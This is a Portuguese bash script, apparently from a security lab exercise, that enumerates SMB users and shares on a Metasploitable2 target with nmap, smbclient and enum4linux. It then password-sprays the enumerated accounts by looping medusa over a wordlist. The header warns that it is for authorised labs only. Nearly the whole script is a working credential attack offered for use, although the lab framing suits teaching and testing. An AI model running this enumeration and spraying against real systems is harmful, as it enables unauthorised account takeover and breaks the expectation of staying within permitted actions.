#!/bin/bash
# ============================================================
# Cenário 3: Enumeração de usuários SMB + Password Spraying
# ============================================================
# ATENÇÃO: execute apenas em laboratório controlado/autorizado.

ALVO="<IP_do_Metasploitable2>"
SENHAS_SPRAY="../wordlists/senhas_spray.txt"
USUARIOS_ENUMERADOS="usuarios_smb_enumerados.txt"

echo "[1/4] Verificando o serviço SMB (139/445)..."
nmap -sV -p 139,445 "$ALVO"

echo "[2/4] Enumerando compartilhamentos e usuários via SMB..."
smbclient -L "//$ALVO/" -N
enum4linux -U "$ALVO" | tee enum4linux_output.txt

echo "[3/4] Extraia manualmente os nomes de usuário encontrados em"
echo "enum4linux_output.txt e salve, um por linha, em $USUARIOS_ENUMERADOS"

echo "[4/4] Executando password spraying: poucas senhas x todos os usuários enumerados..."
while IFS= read -r senha; do
  echo "--- Testando senha: $senha ---"
  medusa -h "$ALVO" \
         -U "$USUARIOS_ENUMERADOS" \
         -p "$senha" \
         -M smbnt \
         -t 4
done < "$SENHAS_SPRAY"

echo "Validação manual: smbclient //$ALVO/<compartilhamento> -U <usuario>%<senha>"
